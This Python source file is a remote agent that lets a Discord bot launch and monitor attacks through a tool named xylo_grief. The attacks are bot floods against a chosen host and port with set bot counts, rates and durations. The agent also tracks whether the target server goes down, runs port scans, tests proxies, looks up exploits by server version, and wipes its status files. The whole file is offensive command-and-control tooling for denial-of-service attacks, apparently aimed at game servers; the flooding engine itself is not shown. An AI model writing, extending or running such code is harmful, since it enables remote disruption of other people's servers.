#!/usr/bin/env python3
"""Local agent bridging Discord bot to xylo_grief processes / modules."""

from __future__ import annotations

import asyncio
import json
import logging
import os
import signal
import subprocess
import sys
from pathlib import Path
from typing import Any, Dict, List, Optional

log = logging.getLogger("xylo.remote.agent")

ROOT = Path(__file__).resolve().parents[1]


class RemoteAgent:
    """Default mode: spawn xylo_grief subprocesses per attack."""

    def __init__(self):
        self._procs: Dict[str, subprocess.Popen] = {}
        self._stats: Dict[str, Dict[str, Any]] = {}
        self._lock = asyncio.Lock()

    async def start(self) -> None:
        log.info("RemoteAgent ready (subprocess mode)")

    async def stop(self) -> None:
        async with self._lock:
            for aid, proc in list(self._procs.items()):
                self._terminate(proc)
                del self._procs[aid]
            self._stats.clear()

    def _terminate(self, proc: subprocess.Popen) -> None:
        try:
            if proc.poll() is None:
                proc.send_signal(signal.SIGTERM)
                try:
                    proc.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    proc.kill()
        except Exception as e:
            log.warning("terminate: %s", e)

    async def launch(self, payload: Dict[str, Any]) -> None:
        attack_id = payload["attack_id"]
        host = payload["host"]
        port = payload["port"]
        vectors = payload.get("vectors", ["botflood"])
        bots = payload.get("bots", 100)
        duration = payload.get("duration", 60)
        rate = payload.get("rate")

        cmd = [
            sys.executable,
            str(ROOT / "xylo_grief.py"),
            "attack",
            "--host",
            str(host),
            "--port",
            str(port),
            "--vectors",
            ",".join(vectors),
            "--bots",
            str(bots),
            "--duration",
            str(duration),
            "--attack-id",
            attack_id,
            "--json-status",
            str(ROOT / "remote" / f"status_{attack_id}.json"),
        ]
        if rate:
            cmd.extend(["--rate", str(rate)])
        if payload.get("confirm_own"):
            cmd.append("--confirm-own")

        env = os.environ.copy()
        env["XYLO_ATTACK_ID"] = attack_id

        proc = subprocess.Popen(
            cmd,
            cwd=str(ROOT),
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            env=env,
        )
        async with self._lock:
            self._procs[attack_id] = proc
            self._stats[attack_id] = {
                "bots_connected": 0,
                "pps": 0,
                "bps": 0,
                "latency_ms": None,
                "errors": 0,
                "server_down": False,
            }
        asyncio.create_task(self._watch(attack_id, proc))

    async def _watch(self, attack_id: str, proc: subprocess.Popen) -> None:
        status_path = ROOT / "remote" / f"status_{attack_id}.json"
        while proc.poll() is None:
            await asyncio.sleep(2)
            if status_path.exists():
                try:
                    data = json.loads(status_path.read_text())
                    async with self._lock:
                        self._stats[attack_id] = data
                except Exception:
                    pass
        async with self._lock:
            self._procs.pop(attack_id, None)
            if attack_id in self._stats:
                self._stats[attack_id]["finished"] = True

    async def status(self, attack_id: str) -> Optional[Dict[str, Any]]:
        async with self._lock:
            return self._stats.get(attack_id)

    async def stop(self, attack_id: str) -> List[str]:
        stopped: List[str] = []
        async with self._lock:
            if attack_id == "all":
                for aid, proc in list(self._procs.items()):
                    self._terminate(proc)
                    stopped.append(aid)
                    del self._procs[aid]
            elif attack_id in self._procs:
                self._terminate(self._procs[attack_id])
                del self._procs[attack_id]
                stopped.append(attack_id)
        return stopped

    async def scan(self, host: str, port_range: str) -> Dict[str, Any]:
        cmd = [
            sys.executable,
            str(ROOT / "xylo_grief.py"),
            "scan",
            "--host",
            host,
            "--ports",
            port_range,
            "--json",
        ]
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            cwd=str(ROOT),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, _ = await proc.communicate()
        try:
            return json.loads(stdout.decode() or "{}")
        except json.JSONDecodeError:
            return {"raw": stdout.decode()[:2000]}

    async def list_exploits(self, version: str) -> Dict[str, Any]:
        path = ROOT / "modules" / "exploits" / "exploitdb.json"
        if not path.exists():
            return {}
        data = json.loads(path.read_text())
        return data.get("version_exploits", {})

    async def proxies_test(self) -> Dict[str, Any]:
        cmd = [sys.executable, str(ROOT / "xylo_grief.py"), "proxies", "test", "--json"]
        proc = await asyncio.create_subprocess_exec(
            *cmd, cwd=str(ROOT), stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, _ = await proc.communicate()
        try:
            return json.loads(stdout.decode() or "{}")
        except json.JSONDecodeError:
            return {"raw": stdout.decode()[:2000]}

    async def wipe(self) -> None:
        async with self._lock:
            for proc in list(self._procs.values()):
                self._terminate(proc)
            self._procs.clear()
            self._stats.clear()
        for p in (ROOT / "remote").glob("status_*.json"):
            try:
                p.unlink()
            except OSError:
                pass
